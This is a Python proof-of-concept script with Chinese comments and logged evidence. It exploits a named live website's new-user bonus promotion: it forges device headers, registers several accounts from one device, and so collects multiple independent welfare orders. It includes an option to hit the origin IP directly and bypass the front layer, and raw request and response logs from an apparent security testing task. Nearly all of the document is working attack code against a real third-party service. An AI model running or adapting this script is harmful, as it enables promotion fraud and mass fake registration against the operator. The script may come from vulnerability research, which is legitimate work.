##############################################################################
# 新人红包「一个设备号 = 一张福利单」设备维度配额失效 —— 可复现脚本
#
# 机理：福利单的发放单元是 X-Device-NO / X-Device-Fingerprint 这对纯客户端自生成
#       字符串。registerSlotDraw 免鉴权按设备落一笔 pending 抽奖值（welfareOrderId=null），
#       注册接口在开号瞬间把该设备 pending 物化成一张真实福利单（独立 orderId）。
#       服务端对设备号零校验、零去重 ⇒ 同一设备号可反复注册，每次产出一张新凭证。
#
# 依赖：pip install msgpack requests
# 目标：https://www.548619.me（源站 23.145.136.178:443）
##############################################################################

import json
import random
import string
import sys
import time

import msgpack
import requests

# ------------------------------- 配置 --------------------------------------
BASE = "https://www.548619.me"
ACTIVITY_ID = "2017612633062132209"   # 新人红包活动 id（从前端注册页/活动页取）
PIN_IP = None                          # 填 "23.145.136.178" 可绕前置层直连源站；None 走域名
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")
PACE = 3.8                             # 单发间隔，串行

rnd = lambda n: "".join(random.choices(string.ascii_lowercase + string.digits, k=n))

DEV_NO = "web-" + rnd(16)              # 本例格式：web- + 16 位 base36；服务端不校验内容
DEV_FP = rnd(20)                       # 客户端自生成的指纹串
PWD = "Aa1" + rnd(9)

S = requests.Session()
S.trust_env = False                    # 不走系统代理；如需隧道自行挂 proxies


def _headers(token=None, ct="application/octet-stream"):
    h = {
        "User-Agent": UA,
        "Accept": "*/*",
        "Content-Type": ct,
        "Origin": BASE,
        "Referer": BASE + "/",
        "X-Device-Type": "C",
        "X-Device-NO": DEV_NO,
        "X-Device-Fingerprint": DEV_FP,
        "X-Device-Model": "chrome",
    }
    if token:
        h["Authorization"] = token
    return h


def _url(path):
    if PIN_IP:
        return BASE.replace("www.548619.me", PIN_IP) + path, "www.548619.me"
    return BASE + path, None


def post(path, body, token=None):
    url, sni = _url(path)
    kw = {"headers": _headers(token), "verify": False, "timeout": 30}
    if sni:
        kw["headers"]["Host"] = sni
    r = S.post(url, data=msgpack.packb(body), **kw)
    time.sleep(PACE)
    return r


def get(path, token=None):
    url, sni = _url(path)
    kw = {"headers": _headers(token), "verify": False, "timeout": 30}
    if sni:
        kw["headers"]["Host"] = sni
    r = S.get(url, **kw)
    time.sleep(PACE)
    return r


def j(r):
    try:
        return r.json()
    except Exception:
        return {"_raw": r.text[:400], "_status": r.status_code}


# --------------------------- Step 1: 按设备落 pending ----------------------
print("[*] DEV_NO =", DEV_NO, " DEV_FP =", DEV_FP)
r = post("/d/frontend/promotion/activityConfig/registerSlotDraw",
         {"activityId": ACTIVITY_ID})
draw = j(r)
award = draw.get("data", {}).get("awardAmount")
print("[1] registerSlotDraw ->", r.status_code, r.text[:200])
print("    pending awardAmount =", award)

# ------------------- Step 2: 用该设备注册第一个账号 ------------------------
acct1 = "qa" + rnd(10)
r = post("/d/auth/member/register", {
    "registerType": 2,
    "account": acct1,
    "password": PWD,
    "confirmPassword": PWD,
    "inviteCode": "",
})
reg1 = j(r)
tok1 = reg1.get("data", {}).get("token")
mid1 = reg1.get("data", {}).get("id")
print("[2] register A ->", r.status_code, "id=", mid1, r.text[:160])

# ------------------- Step 3: 第一个账号的福利单基线 ------------------------
r = post("/d/frontend/promotion/welfare/pageList",
         {"pageNum": 1, "pageSize": 20, "time": "1"}, token=tok1)
pl1 = j(r)
rec1 = (pl1.get("data") or {}).get("records") or []
print("[3] pageList A -> total=", (pl1.get("data") or {}).get("total"),
      "orderIds=", [x.get("orderId") for x in rec1])

# -------- Step 4: 同一 X-Device-NO 再注册第二个账号（关键一步）-----------
acct2 = "qa" + rnd(10)
r = post("/d/auth/member/register", {
    "registerType": 2,
    "account": acct2,
    "password": PWD,
    "confirmPassword": PWD,
    "inviteCode": "",
})
reg2 = j(r)
tok2 = reg2.get("data", {}).get("token")
mid2 = reg2.get("data", {}).get("id")
print("[4] register B (same DEV_NO) ->", r.status_code, "id=", mid2, r.text[:160])
if not tok2:
    sys.exit("[-] 同设备第二次注册被拦 —— 本漏洞不成立（build 可能已加设备维去重）")

# ---------------- Step 5: 新账号是否拿到独立的新福利单 --------------------
r = post("/d/frontend/promotion/welfare/pageList",
         {"pageNum": 1, "pageSize": 20, "time": "1"}, token=tok2)
pl2 = j(r)
rec2 = (pl2.get("data") or {}).get("records") or []
print("[5] pageList B -> total=", (pl2.get("data") or {}).get("total"),
      "record=", json.dumps(rec2[:1], ensure_ascii=False))

ids1 = {x.get("orderId") for x in rec1}
new = [x for x in rec2 if x.get("orderId") not in ids1]
print("\n[VERDICT]")
if new:
    n = new[0]
    print("  + 同设备产出第二张独立福利单: orderId=%s amount=%s status=%s canClaim=%s"
          % (n.get("orderId"), n.get("amount"), n.get("status"), n.get("canClaim")))
    print("  + pending=%s vs 新单 amount=%s -> %s"
          % (award, n.get("amount"), "吻合(注册时物化)" if award == n.get("amount") else "不一致(需复核)"))
    print("  + total 从 %s 变为 %s" % ((pl1.get("data") or {}).get("total"),
                                       (pl2.get("data") or {}).get("total")))
else:
    print("  - 新账号未见新单据，配额未失效")

# ---------------------- Step 6: 资金侧零 delta 对账 ----------------------
for wt in (1, 2):
    r = get("/d/frontend/member/wallet/balance?walletType=%d" % wt, token=tok2)
    print("[6] balance walletType=%d ->" % wt, r.status_code, r.text[:160])

# 判读：wt1/wt2 均 data=0.0 属正常 —— 凭证已入列但未变现，单张兑现仍被
#       depositConditionTip.requiredRechargeAmount 首充门锁死（canClaim=false）。
#       若后续出现 requiredRechargeAmount=0 的单 / canClaim=true / welfare/receive 回 200+金额，
#       或证实首充门按设备/会员计量（一次充值解锁同设备 N 张单）→ 升级 high/critical。

##############################################################################
# 原始报文证据（task#160 / finding_id=3049，2026-11-12T06:44Z 前后，6 发串行）
# 落盘：/root/artex/data/tasks/160/i112102/{s3_03,s4_04,s5_05,s5_06}*.raw
#
# [S3] POST /d/auth/member/register   （无 Authorization，设备头同上）
#      msgpack {"registerType":2,"account":"<自建账号2>","password":"<REDACTED>",
#               "confirmPassword":"<REDACTED>","inviteCode":""}
#      -> 200/582B
#      {"code":"200","msg":"操作成功","data":{"token":"<REDACTED>","tokenExpire":"PT168H",
#       "authType":"member","id":"413655","account":"<自建账号2>","siteCodes":"03",
#       "createTime":1794494655830},"success":true}
#
# [S4] POST /d/frontend/promotion/welfare/pageList  Authorization: <新 token>
#      msgpack {"pageNum":1,"pageSize":20,"time":"1"}
#      -> 200/610B
#      {"code":"200","data":{"records":[{"orderId":"2120890423886090240","title":"新人红包",
#       "amount":6.7,"currency":"CNY","status":3,"canClaim":false,
#       "createdAt":1794494655951,"updatedAt":1794494655951,"expiredTime":1794581055950,
#       "depositConditionTip":"{\"rechargeType\":1,\"requiredRechargeAmount\":100,
#       \"requiredValidBetAmount\":0,\"prizeType\":1,\"activityForm\":2}",
#       "actionButtonType":2,"bizOrderNo":"2120890423886090240","bettingAmount":0.0,
#       "receivedAt":null}],"total":"1","size":"20","current":"1","pages":"1"},"success":true}
#
# [对照] 同设备首单（memberId=413121）：orderId=2120845904654245888 / amount=5.0 /
#        requiredRechargeAmount=100 —— 与 S4 的 orderId、bizOrderNo 均不同，是两张独立单据；
#        S4 金额 6.7 == 该设备 pending awardAmount 6.7（draw 回包 welfareOrderId=null），
#        createdAt 距 S3 createTime 仅 +121ms ⇒ 注册时刻按设备 pending 物化。
#
# [S5/S6] GET /d/frontend/member/wallet/balance?walletType=1 / =2
#      -> 均 200/83B  data=0.0  norm=d8ac9cf3580a5cc4（两通道同值同指纹，与历史零余额基线一致）
#
# 关联：本条目正面证实 kb#28403 遗留的未验证缝隙（「同一设备头再注册新账号是否会把
#       冻结的 pending 物化成第二张福利单」）。registerSlotDraw 二次回 200+awardAmount
#       仍是同值成功壳，不能单独作为凭证新增的判据 —— 必须看 welfare/pageList 的 orderId delta。
#
# 脱敏说明：正文 token/密码/<自建账号> 已按规矩替换；设备号与指纹为客户端自生成随机串，
#           每轮重新生成即可，保留格式供对照（web- + 16 位 base36 / 20 位 base36）。
##############################################################################